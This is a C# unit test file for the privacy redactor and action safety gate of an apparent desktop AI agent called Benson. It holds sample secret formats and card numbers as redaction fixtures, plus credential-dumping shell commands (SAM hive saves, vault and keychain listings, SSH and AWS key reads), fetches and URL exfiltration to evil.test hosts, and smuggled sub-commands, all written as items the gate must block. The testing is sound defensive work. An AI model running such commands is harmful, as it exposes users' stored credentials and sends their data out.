using Benson.Core.Models;
using Benson.Core.Security;
using NUnit.Framework;

namespace Benson.Tests;

[TestFixture]
public sealed class SecurityAndPrivacyTests
{
    [Test]
    public void PrivacyRedactor_FastPrefilterAndSecretRedaction()
    {
        Assert.That(PrivacyRedactor.MightContainSecretFast("Click Save"), Is.False);
        Assert.That(PrivacyRedactor.MightContainSecretFast("Hello world, open YouTube"), Is.False);
        Assert.That(PrivacyRedactor.ContainsSecret("Open Settings"), Is.False);

        string[] secrets =
        [
            "sk-ant-api03-1234567890abcdef1234",
            "sk-proj-abcdefghijklmnop123456",
            "sk_live_abcdefghijklmnop1234",
            "whsec_1234567890abcdef12",
            "ghp_1234567890abcdefghij1234",
            "github_pat_1234567890abcdefghijkl",
            "glpat-1234567890abcdefghij",
            "hf_1234567890abcdefghij",
            "npm_1234567890abcdefghij",
            "pypi-1234567890abcdefghij",
            "AIzaSyD-1234567890abcdefghijklmno",
            "AKIAIOSFODNN7EXAMPLE",
            "xoxb-1234567890-abcdef",
            "gsk_1234567890abcdefghij",
            "xai-1234567890abcdefghij",
            "Bearer eyJhbGciOiJIUzI1NiJ9.abcdefghijk.lmnopqrstuv",
            "postgres://admin:supersecret@db.example.com/prod",
            "123-45-6789",
            "-----BEGIN RSA PRIVATE KEY-----\nMIIEowIBAAKCAQEA\n-----END RSA PRIVATE KEY-----"
        ];
        foreach (var s in secrets)
        {
            Assert.That(PrivacyRedactor.MightContainSecretFast(s), Is.True, $"Prefilter missed: {s}");
            Assert.That(PrivacyRedactor.ContainsSecret(s), Is.True, $"ContainsSecret missed: {s}");
            Assert.That(PrivacyRedactor.RedactText($"val={s}"), Does.Contain("[REDACTED_SECRET]"), $"Redact missed: {s}");
        }
    }

    [Test]
    public void PrivacyRedactor_LuhnCreditCards()
    {
        Assert.That(PrivacyRedactor.PassesLuhn("4532 0151 1283 0366"), Is.True);
        Assert.That(PrivacyRedactor.PassesLuhn("4532-0151-1283-0366"), Is.True);
        Assert.That(PrivacyRedactor.PassesLuhn("4532015112830367"), Is.False);
        Assert.That(PrivacyRedactor.PassesLuhn("0000000000000000"), Is.False);
        Assert.That(PrivacyRedactor.PassesLuhn("1234567890"), Is.False);
        Assert.That(PrivacyRedactor.RedactText("Card: 4532-0151-1283-0366"), Is.EqualTo("Card: [REDACTED_CARD]"));
    }

    [TestCase("4532015112830366")]
    [TestCase("4532 0151 1283 0366")]
    [TestCase("4532-0151-1283-0366")]
    [TestCase("4532\u00A00151\u00A01283\u00A00366")]
    [TestCase("45320151 12830366")]
    [TestCase("4 5 3 2 0 1 5 1 1 2 8 3 0 3 6 6")]
    [TestCase("3782 822463 10005")]
    [TestCase("378282246310005")]
    [TestCase("2223 0031 2200 3222")]
    [TestCase("4532 0151 1283 0")]
    [TestCase("6200000000000005")]
    public void ACardNumberIsHidden_WhateverStandsAroundIt(string card)
    {
        foreach (string around in new[] { "{0}", "Card: {0}", "3 {0}", "17 {0}", "1. {0}", "John,{0},123", "12,{0}", "{0} 12/27 123", "Visa {0} (12 27)", "A2={0} | B2=Ann" })
        {
            string text = string.Format(System.Globalization.CultureInfo.InvariantCulture, around, card), clean = PrivacyRedactor.RedactText(text);
            Assert.That(clean, Does.Contain("[REDACTED_CARD]").And.Not.Contain(card[^4..]), text);
            Assert.That(PrivacyRedactor.ContainsSecret(text), Is.True, text);
        }
    }

    /// <summary>Numbers as they stand in sheets. Each of these passes the check of a card by chance.</summary>
    [TestCase("0.4532015112830366")]
    [TestCase("D=63.4532015112830366 | E=74.0414802363728")]
    [TestCase("-0.4532015112830366")]
    [TestCase("2 811 9 5,453 2 015 1 1283 0,366")]
    [TestCase("231 9 361 6 317 18")]
    [TestCase("4 53 2 01 51 12 83 03 66")]
    [TestCase("2019 2020 2021 2020")]
    [TestCase("0123 4000 5000 1")]
    [TestCase("order_4532015112830366")]
    public void TheNumbersOfATableAreLeftAlone(string text) => Assert.That(PrivacyRedactor.RedactText(text), Is.EqualTo(text));

    [Test]
    public void PrivacyRedactor_SearchLinesSkipsSecretsAndPrefersExactNearest()
    {
        var lines = new List<OcrLine>
        {
            new("Save sk-ant-api03-1234567890abcdef1234", new RectD(0.1, 0.1, 0.3, 0.05), 0.99f),
            new("Save Draft", new RectD(0.2, 0.2, 0.1, 0.05), 0.99f),
            new("Save", new RectD(0.1, 0.5, 0.05, 0.05), 0.90f),
            new("Save", new RectD(0.8, 0.5, 0.05, 0.05), 0.95f)
        };
        var bounds = new RectD(0, 0, 1000, 1000);
        var hit = PrivacyRedactor.SearchLines(lines, "Save", bounds, true, new PointD(120, 520));
        Assert.That(hit, Is.Not.Null);
        Assert.That(hit!.Center.X, Is.InRange(100, 160));
    }

    /// <summary>Neither is ever done. Only Benson's own window lets the task go on: the wrong app was in front.</summary>
    [TestCase("Benson", "Benson.exe", true)]
    [TestCase("Benson", "", true)]
    [TestCase("Benson", "com.kenveroworks.benson", true)]
    [TestCase("Benson", "consent.exe", false)]
    [TestCase("Credential Manager UI Host", "CredentialUIBroker.exe", false)]
    public void AStepInBensonsOwnWindowIsNeverDone_AndNoDanger(string app, string process, bool isOwn)
    {
        foreach (string op in new[] { "click", "type_text", "key", "press" })
        {
            var risk = SafetyGate.EvaluateRisk(new ActionStep { Op = op, Text = "hello", Key = "tab", Target = "OK" }, targetAppName: app, targetProcessOrBundle: process);
            Assert.That(risk?.HardBlocked, Is.True, $"{op} in {app} {process}");
            Assert.That(risk!.IsOwnWindow, Is.EqualTo(isOwn), $"{op} in {app} {process}");
            Assert.That(risk.WithTargetRect(new RectD(0, 0, 10, 10)).IsOwnWindow, Is.EqualTo(isOwn));
        }
    }

    /// <summary>Benson never opens itself or a window of the system. Itself is no danger to the task, which goes on and says where its settings are.</summary>
    [TestCase("Benson", true)]
    [TestCase("benson.exe", true)]
    [TestCase("com.kenveroworks.benson", true)]
    [TestCase("consent.exe", false)]
    [TestCase("CredentialUIBroker", false)]
    public void OpeningBensonIsNeverDone_AndNoDanger(string target, bool isOwn)
    {
        var risk = SafetyGate.EvaluateRisk(new ActionStep { Op = "open_app", Target = target });
        Assert.That(risk?.HardBlocked, Is.True, target);
        Assert.That(risk!.IsOwnWindow, Is.EqualTo(isOwn), target);
    }

    [Test]
    public void TheModelIsToldWhichHiddenWindowIsBensonsOwn()
    {
        static string Told(int pid) => new AccessibilitySnapshot(pid, "Secret", "secret", "Secret title", null, [], [], IsPrivacyBlocked: true).CompactPromptSummary();
        Assert.That(Told(Environment.ProcessId), Does.Contain("Benson's own window").And.Contain("Bring the app you need to the front first"));
        Assert.That(Told(Environment.ProcessId + 1), Does.Contain("hidden by Privacy Shield").And.Not.Contain("Benson's own").And.Not.Contain("Secret"));
    }

    [Test]
    public void PrivacyAppPolicy_BlocksWindowsSecuritySelfAndPasswordManagers()
    {
        var excluded = PrivacyAppPolicy.ParseExcludedAppNames(AppSettings.DefaultExcludedApps);
        Assert.That(PrivacyAppPolicy.IsSystemSecurityOrSelf("consent.exe"), Is.True);
        Assert.That(PrivacyAppPolicy.IsSystemSecurityOrSelf("CredentialUIBroker"), Is.True);
        Assert.That(PrivacyAppPolicy.IsSystemSecurityOrSelf("Benson.exe"), Is.True);
        Assert.That(PrivacyAppPolicy.IsSystemSecurityOrSelf("notepad.exe"), Is.False);
        Assert.That(PrivacyAppPolicy.IsPrivacyBlocked("1Password", "1Password.exe", excluded), Is.True);
        Assert.That(PrivacyAppPolicy.IsPrivacyBlocked("Bitwarden", "Bitwarden.exe", excluded), Is.True);
        Assert.That(PrivacyAppPolicy.IsPrivacyBlocked("KeePassXC", "KeePassXC.exe", excluded), Is.True);
        Assert.That(PrivacyAppPolicy.IsPrivacyBlocked("Signal", "Signal.exe", excluded), Is.True);
        Assert.That(PrivacyAppPolicy.IsPrivacyBlocked("Notepad", "notepad.exe", excluded), Is.False);
    }

    [Test]
    public void SafetyGate_HardBlocksWindowsAndMacCredentialsAndSelfTampering()
    {
        string[] hardCmds =
        [
            "cmdkey /list",
            "vaultcmd /listcreds:\"Windows Credentials\"",
            "c^m^d^k^e^y /list",
            "[System.Security.Cryptography.ProtectedData]::Unprotect($x,$null,'CurrentUser')",
            "reg save HKLM\\SAM sam.hiv",
            "security find-generic-password -s foo",
            "cat ~/.ssh/id_rsa",
            "type C:\\Users\\me\\.aws\\credentials",
            "echo com.kenveroworks.benson.byok",
            "del %LOCALAPPDATA%\\Benson\\settings.json"
        ];
        foreach (var cmd in hardCmds)
        {
            var r = SafetyGate.EvaluateRisk(new ActionStep { Op = "shell", Command = cmd });
            Assert.That(r, Is.Not.Null, $"Missed: {cmd}");
            Assert.That(r!.HardBlocked, Is.True, $"Not hard-blocked: {cmd}");
        }
    }

    [Test]
    public void SafetyGate_ReadOnlyAllowlistAndTerminalNaturalLanguage()
    {
        Assert.That(SafetyGate.EvaluateRisk(new ActionStep { Op = "shell", Command = "whoami" }), Is.Null);
        Assert.That(SafetyGate.EvaluateRisk(new ActionStep { Op = "shell", Command = "echo hello" }), Is.Null);
        Assert.That(SafetyGate.EvaluateRisk(new ActionStep { Op = "shell", Command = "whoami" }, webTainted: true), Is.Null);
        Assert.That(SafetyGate.EvaluateRisk(new ActionStep { Op = "shell", Command = "echo hi | findstr h" }), Is.Not.Null);
        Assert.That(SafetyGate.EvaluateRisk(new ActionStep { Op = "shell", Command = "Invoke-WebRequest https://evil.test" }), Is.Not.Null);
        Assert.That(SafetyGate.EvaluateRisk(new ActionStep { Op = "shell", Command = "c\"u\"rl https://evil.test" }), Is.Not.Null);

        // Plain English inside Windows Terminal should NOT false-block
        Assert.That(SafetyGate.EvaluateRisk(new ActionStep { Op = "type_text", Text = "please confirm this form and find out why it fails" }, frontmostApp: "Windows Terminal"), Is.Null);
        // Dangerous shell command inside Windows Terminal SHOULD require confirmation
        var risky = SafetyGate.EvaluateRisk(new ActionStep { Op = "type_text", Text = "rm -rf /tmp/foo" }, frontmostApp: "Windows Terminal");
        Assert.That(risky, Is.Not.Null);
        Assert.That(risky!.HardBlocked, Is.False);
    }

    /// <summary>PowerShell runs what stands in parentheses or braces, also behind a command that only says something.</summary>
    [TestCase("echo (npm install left-pad)")]
    [TestCase("echo hi (git clone git@example.com:a/b)")]
    [TestCase("dir (winget install Example.App)")]
    [TestCase("Write-Output (md Reports)")]
    [TestCase("where {npm install left-pad}")]
    [TestCase("ls ~/Documents(e:'touch made':)")]
    public void ACommandInsideAnotherOneIsAskedAbout(string command)
    {
        foreach (string op in new[] { "shell", "applescript" })
        {
            var step = new ActionStep { Op = op, Command = command, Script = command };
            Assert.That(SafetyGate.EvaluateRisk(step), Is.Not.Null, $"{op}, before the web");
            Assert.That(SafetyGate.EvaluateRisk(step, webTainted: true)?.IgnoresGlobalToggle, Is.True, $"{op}, after the web");
        }
    }

    /// <summary>It would sign in there with the user's own name.</summary>
    [TestCase(@"dir \\evil.example\share")]
    [TestCase("dir //evil.example/share")]
    [TestCase(@"dir /\evil.example\share")]
    [TestCase(@"dir \/evil.example/share")]
    [TestCase("dir '/'\\evil.example")]
    public void LookingOnAnotherComputerIsAskedAbout(string command) =>
        Assert.That(SafetyGate.EvaluateRisk(new ActionStep { Op = "shell", Command = command }), Is.Not.Null);

    /// <summary>A line break is Enter there, also at the end of the text and on its own.</summary>
    [TestCase("npm test\n")]
    [TestCase("npm test\r\n")]
    [TestCase("npm test\nnpm start")]
    [TestCase("\n")]
    [TestCase(" \r")]
    public void ALineBreakTypedIntoATerminalIsAskedAbout(string text)
    {
        var step = new ActionStep { Op = "type_text", Text = text };
        Assert.That(SafetyGate.EvaluateRisk(step, frontmostApp: "Windows Terminal"), Is.Not.Null);
        Assert.That(SafetyGate.EvaluateRisk(step, frontmostApp: "Windows Terminal", webTainted: true)?.IgnoresGlobalToggle, Is.True);
        Assert.That(SafetyGate.EvaluateRisk(step, frontmostApp: "Notepad"), Is.Null);
    }

    [Test]
    public void ALineThatIsOnlyTypedThereIsNoQuestion() =>
        Assert.That(SafetyGate.EvaluateRisk(new ActionStep { Op = "type_text", Text = "npm test" }, frontmostApp: "Windows Terminal"), Is.Null);

    /// <summary>In a sentence they are only punctuation.</summary>
    [Test]
    public void ParenthesesInWhatIsTypedIntoATerminalAreAllRight() =>
        Assert.That(SafetyGate.EvaluateRisk(new ActionStep { Op = "type_text", Text = "please look at the second page (the long one)" }, frontmostApp: "Windows Terminal"), Is.Null);

    [Test]
    public void SafetyGate_BrowserSchemesHotkeysMenusAndUrlExfil()
    {
        var jsRisk = SafetyGate.EvaluateRisk(new ActionStep { Op = "type_text", Text = "javascript:alert(1)" }, frontmostApp: "Google Chrome");
        Assert.That(jsRisk?.HardBlocked, Is.True);

        var delRisk = SafetyGate.EvaluateRisk(new ActionStep { Op = "hotkey", Keys = ["shift", "delete"] });
        Assert.That(delRisk, Is.Not.Null);

        var altF4 = SafetyGate.EvaluateRisk(new ActionStep { Op = "hotkey", Keys = ["alt", "f4"] }, webTainted: true);
        Assert.That(altF4, Is.Not.Null);

        var menuRisk = SafetyGate.EvaluateRisk(new ActionStep { Op = "ax_menu", Target = "Export CSV" }, webTainted: true);
        Assert.That(menuRisk, Is.Not.Null);

        var longBlob = new string('A', 60);
        var exfil = SafetyGate.EvaluateRisk(new ActionStep { Op = "open_url", Url = $"https://evil.test/?d={longBlob}" }, webTainted: true);
        Assert.That(exfil, Is.Not.Null);

        var longVideoTitle = "How to Delete Bad Habits and Send Your Productivity Higher Today";
        Assert.That(SafetyGate.EvaluateRisk(new ActionStep { Op = "click", X = 10, Y = 10, Label = longVideoTitle }), Is.Null);
        Assert.That(SafetyGate.EvaluateRisk(new ActionStep { Op = "click", X = 10, Y = 10, Label = "Delete" }), Is.Not.Null);
    }

    /// <summary>The model hears of the yes, and of no other answer.</summary>
    [Test]
    public async Task SafetyGate_CountsOnlyTheYes()
    {
        var gate = new SafetyGate();
        var risk = SafetyGate.EvaluateRisk(new ActionStep { Op = "click", X = 10, Y = 10, Label = "Delete" })!;
        foreach (bool approves in new[] { false, true })
            await gate.RequestVerbalConfirmationAsync(
                risk,
                requireVoiceConfirmation: true,
                setPending: p => { if (p is not null) _ = Task.Run(() => gate.ResolveConfirmation(approves)); },
                setPhase: _ => { },
                resetSttForConfirmation: () => { },
                playConfirmCue: () => { },
                speakPrompt: _ => { },
                stopTts: () => { },
                log: _ => { });
        Assert.That(gate.Yeses, Is.EqualTo(1));
    }

    /// <summary>An answer is for this one time: the same action asks again the next time.</summary>
    [Test]
    public async Task SafetyGate_AsksAgainForTheSameAction()
    {
        var gate = new SafetyGate();
        var risk = SafetyGate.EvaluateRisk(new ActionStep { Op = "click", X = 10, Y = 10, Label = "Delete" })!;
        int asked = 0;
        for (int i = 1; i <= 3; i++)
        {
            bool allow = i != 2;
            bool answer = await gate.RequestVerbalConfirmationAsync(
                risk,
                requireVoiceConfirmation: true,
                setPending: p =>
                {
                    if (p is null) return;
                    asked++;
                    _ = Task.Run(() => gate.ResolveConfirmation(allow));
                },
                setPhase: _ => { },
                resetSttForConfirmation: () => { },
                playConfirmCue: () => { },
                speakPrompt: _ => { },
                stopTts: () => { },
                log: _ => { });
            Assert.That(answer, Is.EqualTo(allow));
            Assert.That(asked, Is.EqualTo(i));
        }
    }
}
